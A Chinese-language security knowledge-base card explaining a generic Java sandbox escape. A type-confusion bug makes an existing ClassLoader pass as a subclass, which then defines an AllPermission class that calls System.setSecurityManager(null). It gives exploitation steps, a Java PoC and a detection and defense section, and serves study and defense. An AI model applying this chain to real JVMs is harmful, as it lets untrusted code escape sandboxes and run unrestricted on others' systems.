---
id: binary-pwn-sandbox-escape-java-type-confusion-classloader-subclass-defineclass
title: Java 类型混淆沙箱逃逸通用链：把现有 ClassLoader 混淆成 ClassLoader 子类 Help，子类上下文调 protected defineClass 签发 AllPermission 类，doPrivileged 内 System.setSecurityManager(null)
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: java-type-confusion-classloader-subclass-defineclass-allpermission
tags:
- java
- sandbox-escape
- securitymanager
- type-confusion
- classloader
- defineclass
- protectiondomain
- allpermission
- doprivileged
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1424
  verified_at: '2026-12-20T12:46:59+08:00'
  notes: 已对照原文 3.1.1 节核对；Help/DefaultHelper 代码、三步走与 doPrivileged 说明均与原文一致；为通用逃逸链模板，需类型混淆原语（CVE-2017-3272 等）落地
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-java-type-confusion-classloader-subclass-defineclass/
draft: false
kb_aliases:
- 类型混淆逃逸 Java 沙箱
- ClassLoader 子类 Help
- Help.doWork defineClass
- 类型混淆 defineClass protected
- doPrivileged 关闭 SecurityManager
- 类型混淆禁用安全管理器
- use_type_confusion_to_convert_to_Help
- DefaultHelper PrivilegedExceptionAction
---

## 一句话结论

拿到任意 Java 类型混淆原语（VM 认为对象类型是 A、实际是 B）后，通用逃逸链是：不新建 ClassLoader（避开 `ClassLoader` 构造函数的 `createClassLoader` 权限检查），而是取环境里现有的 ClassLoader 实例（`Help.class.getClassLoader()`，无权限要求），用类型混淆把它「变成」`Help`（`extends ClassLoader` 的子类）类型的对象 h；再调用 `Help` 的静态方法 `doWork(Help h)`——在 VM 看来 h 是 ClassLoader 子类，因此可以合法调用 protected 的 `defineClass()`——用带 `AllPermission` 的 `ProtectionDomain` 定义攻击者提供的 `DefaultHelper` 类字节码并 `newInstance()`；该类构造器用 `AccessController.doPrivileged(this)` 截断栈检查后在 `run()` 里执行 `System.setSecurityManager(null)`，安全管理器被卸下，沙箱逃逸。

## 原理

- **为什么目标是 `ClassLoader.defineClass()`**：`defineClass(name, bytes, off, len, ProtectionDomain)` 允许调用方显式传入保护域；调用方能构造 `Permissions` 并 `add(new AllPermission())`，等于给自己新定义的类签发完整权限。有了全权限类并能让它运行，就能执行 `System.setSecurityManager(null)`（该操作本身需要 `RuntimePermission("setSecurityManager")`，由 AllPermission 满足）。
- **为什么要绕**：`defineClass()` 是 `protected`，只能由 `ClassLoader` 内的方法或 `ClassLoader` 的子类调用；直接 `new` 一个 `ClassLoader` 子类会因 `ClassLoader` 构造函数检查 `createClassLoader` 权限而抛 `SecurityException`。所以不能走「自己造 ClassLoader」，要走「已有真实例 + 子类视角」。
- **类型混淆怎么帮上忙**：定义 `public class Help extends ClassLoader implements Serializable`，其中 `public static void doWork(Help h)` 里调用 `h.defineClass(...)`。Java 对 protected 成员的访问检查要求：调用方类是声明类的子类（`Help extends ClassLoader` ✓），且实例方法的目标引用在 VM 类型系统中必须是调用方类（或子类）类型。通过类型混淆使 VM 把 `cl`（实际是 `ClassLoader` 实例）视为 `Help` 类型后，`doWork(h)` 中的 `h.defineClass(...)` 在 VM 的访问检查看来完全合法；实际对象仍是原 ClassLoader 实例，方法体 `defineClass` 可用。
- **三步走（原文）**：
  1. `Object cl = Help.class.getClassLoader();`（检索应用类加载器，无权限要求）
  2. `Help h = use_type_confusion_to_convert_to_Help(cl);`（利用类型混淆让 VM 把 cl 视为 Help）
  3. `Help.doWork(h);`（在子类上下文定义全权限类并实例化，禁用安全管理器）
- **doWork 内部**：`buffer = BypassExploit.getDefaultHelper()`（攻击者控制的 `DefaultHelper` 类字节码，只加载不立即执行）→ 构造 `URL("file:///")` 与空证书的 `CodeSource`，`Permissions` 加 `AllPermission`，得到 `ProtectionDomain` → `h.defineClass("DefaultHelper", buffer, 0, buffer.length, protectionDomain)` → `cls.newInstance()`。
- **为什么必须 doPrivileged**：`DefaultHelper` 构造器里 `AccessController.doPrivileged(this)`，`run()` 里 `System.setSecurityManager(null)`。调用栈里包含无权限的 `main()`，若不做 `doPrivileged` 权限检查会沿栈上查到 main 并失败；`doPrivileged` 把检查截断在 `DefaultHelper` 这一帧（其域含 AllPermission），于是通过。
- **类型混淆为什么难防**：Java 出于性能考虑不会在每次使用对象 o 时对其类型 T 做检查（原文讨论）；这正是「VM 认为类型 A、实际类型 B」得以成立的原因。

## 触发条件

- 目标 JVM 启用 SecurityManager（沙箱以安全管理器 + 策略运行）。
- 存在一个可用的类型混淆原语（如 CVE-2017-3272 的 Atomic*FieldUpdater 越权写 protected volatile 字段，或其他可把引用类型混淆的漏洞），能把已有对象的 VM 静态类型变成攻击者指定的类。
- 攻击者能在该 JVM 内执行 Java 代码，并能取到一个 `ClassLoader` 实例（`SomeHelpClass.class.getClassLoader()` 即可）。
- 不需要策略授予 `createClassLoader` 权限（这正是本链与「自建 ClassLoader」链的关键差别）；也不需要反射权限。

## 利用步骤

1. 取得任意可用的类型混淆原语（例如 CVE-2017-3272 写 protected volatile 字段）。
2. 编写 `Help extends ClassLoader implements Serializable`，静态方法 `doWork(Help h)` 中：读取攻击者控制的 `DefaultHelper` 类字节码；构造含 AllPermission 的 `ProtectionDomain`；调用 `h.defineClass("DefaultHelper", buffer, 0, buffer.length, pd)`；`newInstance()`。
3. 编写 `DefaultHelper implements PrivilegedExceptionAction<Void>`：构造器调用 `AccessController.doPrivileged(this)`，`run()` 执行 `System.setSecurityManager(null)`。
4. `Object cl = Help.class.getClassLoader();`
5. 用类型混淆把 `cl` 转成 `Help` 类型：`Help h = use_type_confusion_to_convert_to_Help(cl);`
6. `Help.doWork(h);` → 定义并实例化全权限类 → 禁用安全管理器 → 之后任意 `Runtime.exec`/文件/网络操作不再受限。

## PoC

```java
// Help：ClassLoader 子类，借子类上下文调用 protected defineClass
public class Help extends ClassLoader implements Serializable {
  public static void doWork(Help h) throws Throwable {
    byte[] buffer = BypassExploit.getDefaultHelper();   // 攻击者提供的 DefaultHelper 字节码
    URL url = new URL("file:///");
    Certificate[] certs = new Certificate[0];
    Permissions perm = new Permissions();
    perm.add(new AllPermission());
    ProtectionDomain protectionDomain =
        new ProtectionDomain(new CodeSource(url, certs), perm);
    Class cls = h.defineClass("DefaultHelper", buffer, 0,
        buffer.length, protectionDomain);
    cls.newInstance();
  }
}

// 三步走
Object cl = Help.class.getClassLoader();               // 1. 取现有 ClassLoader，无权限要求
Help h = use_type_confusion_to_convert_to_Help(cl);    // 2. 类型混淆：VM 把 cl 视为 Help
Help.doWork(h);                                        // 3. 定义全权限类并实例化

// DefaultHelper：全权限类，doPrivileged 截断栈检查后卸掉安全管理器
public class DefaultHelper implements PrivilegedExceptionAction<Void> {
  public DefaultHelper() {
    AccessController.doPrivileged(this);
  }
  public Void run() throws Exception {
    System.setSecurityManager(null);
    return null;
  }
}
```

## 变体与关联

- 关联（同一主题）：[[binary-pwn-sandbox-escape-java-atomicreferencefieldupdater-type-confusion-cve-2017-3272]]（本文给出的具体类型混淆原语：CVE-2017-3272，把 A 写入 B 型 protected volatile 字段）、[[binary-pwn-sandbox-escape-classloader-allpermission-doprivileged]]（另一条路：策略授予 `createClassLoader` 时直接自建 ClassLoader + defineClass AllPermission + doPrivileged；本链不需要该权限，而是用类型混淆复用现有 ClassLoader）、[[binary-pwn-sandbox-escape-java-privileged-deserialization-classloader-cve-2010-0094]]（用反序列化拿到 ClassLoader 实例后定义 AllPermission 类的同类终点）、[[binary-pwn-sandbox-escape-java-setsecuritymanager-null-disable]]（setSecurityManager(null) 本身的权限门槛）、[[binary-pwn-sandbox-escape-java-directintbuffer-int-overflow-cve-2015-4843]]、[[binary-pwn-sandbox-escape-java-uninitialized-instance-cve-2017-3289]]（另外两条以类型混淆/实例化绕过来关停 SecurityManager 的 Java 沙箱逃逸）。
- 边界：本卡是「类型混淆 → 沙箱逃逸」的通用模板，需要先有一个可用的类型混淆漏洞才能落地；若 JVM 没有类型混淆原语则无意义。`defineClass` 的访问在 JMX/模块封装较严的高版本 JDK 会受额外限制，需按目标版本核对。

## 检测与防御

- 检测：进程内出现「ClassLoader 实例被当作其子类传递」的异常类型使用（JVM 层看不到，但可监控非常规的 `defineClass` 调用与 `setSecurityManager(null)` 的调用栈）；应用侧对 `getClassLoader()` 暴露的对象缺少隔离；审计同一 JVM 内先出现类型混淆特征（如目标类和字段类型不一致的 Unsafe 写入）随后出现 ClassLoader 自定义加载。
- 防御：升级 JDK 修复类型混淆类漏洞（如 CVE-2017-3272 → 1.8_121）；减少沙箱内可用的 ClassLoader 引用（避免 `X.class.getClassLoader()` 泄露）；尽量不要在不可信代码同 JVM 内使用 SecurityManager 作为唯一隔离（JDK 17 deprecated、JDK 18 默认需 allow、JDK 24 移除）；使用进程级隔离；开启可达性/反射与 defineClass 的运行时监控。
